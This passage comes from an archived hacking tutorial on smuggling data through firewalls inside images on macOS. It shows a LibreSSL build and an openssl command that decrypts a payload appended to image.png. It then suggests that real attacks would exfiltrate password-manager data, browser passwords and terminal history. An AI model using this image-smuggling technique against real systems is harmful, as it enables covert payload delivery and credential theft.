checking whether build environment is sane... yes
checking for a thread-safe mkdir -p... /usr/bin/mkdir -p

...

make[1]: Entering directory '/opt/libressl-2.8.2/man'
make[1]: Nothing to be done for 'all'.
make[1]: Leaving directory '/opt/libressl-2.8.2/man'
make[1]: Entering directory '/opt/libressl-2.8.2'
make[1]: Nothing to be done for 'all-am'.
make[1]: Leaving directory '/opt/libressl-2.8.2'
```

Then, use **make install** to install the necessary software into the appropriate system directories.

```bash
~$ make install

make install
Making install in crypto
make[1]: Entering directory '/opt/libressl-2.8.2/crypto'
make  install-am
make[2]: Entering directory '/opt/libressl-2.8.2/crypto'

...

make[2]: Nothing to be done for 'install-exec-am'.
 /usr/bin/mkdir -p '/usr/local/lib/pkgconfig'
 /usr/bin/install -c -m 644 libcrypto.pc libssl.pc libtls.pc openssl.pc '/usr/local/lib/pkgconfig'
make[2]: Leaving directory '/opt/libressl-2.8.2'
make[1]: Leaving directory '/opt/libressl-2.8.2'
```

Finally, use the **[ldconfig](https://manpages.ubuntu.com/manpages/precise/man8/ldconfig.8.html)** command to create the necessary links and cache to the most recent shared libraries.

```bash
~$ ldconfig
```

To verify the installation was successful, use the **[whereis](https://null-byte.wonderhowto.com/how-to/hack-like-pro-linux-basics-for-aspiring-hacker-part-4-finding-files-0147327/)** command to find the **openssl** binaries.

```bash
~$ whereis openssl

openssl: /usr/bin/openssl /usr/local/bin/openssl /usr/share/man/man1/openssl.1ssl.gz
```

The binary in /usr/local/bin/ is the newest version and can be verified using the below **openssl** command.

```bash
~$ /usr/local/bin/openssl version

LibreSSL 2.8.2
```

With the installation taken care of, data in the image is extractable and decrypted using the below command.

```bash
~$ /usr/local/bin/openssl enc -d -aes-256-cbc -a -A -pass pass:password123 -in <(tail -n1 image.png)

total 80
drwx------+ 19 user  staff   608B May  3 02:22 Desktop
drwxr-xr-x+ 17 user  staff   544B May  3 01:00 .
-rw-------   1 user  staff    55B May  3 01:00 .lesshst
drwx------  59 user  staff   1.8K May  2 23:48 .bash_sessions
-rw-------   1 user  staff    23K May  2 22:17 .bash_history
-rw-r--r--@  1 user  staff   8.0K May  2 22:11 .DS_Store
drwx------   7 user  staff   224B Apr 28 06:46 .Trash
drwx------+ 33 user  staff   1.0K Apr 26 21:33 Documents
drwx------@ 55 user  staff   1.7K Apr 25 06:58 Library
drwxr-xr-x  15 user  staff   480B Nov 18 11:36 .atom
drwx------+  4 user  staff   128B Nov 18 06:32 Downloads
drwx------   3 user  staff    96B Nov 18 05:51 .config
drwx------+  3 user  staff    96B Oct 29  2018 Movies
drwx------+  3 user  staff    96B Oct 29  2018 Music
drwx------+  3 user  staff    96B Oct 29  2018 Pictures
drwxr-xr-x+  4 user  staff   128B Oct 29  2018 Public
drwxr-xr-x   5 root  admin   160B Oct 29  2018 ..
```

The payload (**ls**) used in this article is a simple example. In a real scenario, an attacker may design the script to locate and exfiltrate [LastPass](https://lastpass.com/support.php?cmd=showfaq&id=425) and [1Passwords](https://discussions.agilebits.com/discussion/comment/90841/#Comment_90841) data for [offline brute-force attackers](https://null-byte.wonderhowto.com/how-to/hacking-macos-hack-mac-password-without-changing-0189001/#jump-step6). Other exfiltration attacks may involve [cached browser passwords](https://null-byte.wonderhowto.com/how-to/hacking-macos-dump-passwords-stored-firefox-browsers-remotely-0185234/), [Terminal history](https://null-byte.wonderhowto.com/how-to/hacking-macos-perform-situational-awareness-attacks-part-2-finding-files-history-usb-devices-0186647/#jump-2examinethetargetsterminalhistory), [web traffic](https://null-byte.wonderhowto.com/how-to/hacking-macos-sniff-passwords-mac-real-time-part-1-packet-exfiltration-0186088/), and [any data the attacker deems worthy](https://null-byte.wonderhowto.com/how-to/ultimate-guide-hacking-macos-0188749/) of stealing.

For questions and concerns, leave a comment below or perform open-source intelligence gathering to locate my email address. If all else fails, message me on Twitter [@tokyoneon_](https://x.com/tokyoneon_).


> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/hacking-macos-use-images-smuggle-data-through-firewalls-0197128/) before 2022 and is reproduced here for archival purposes.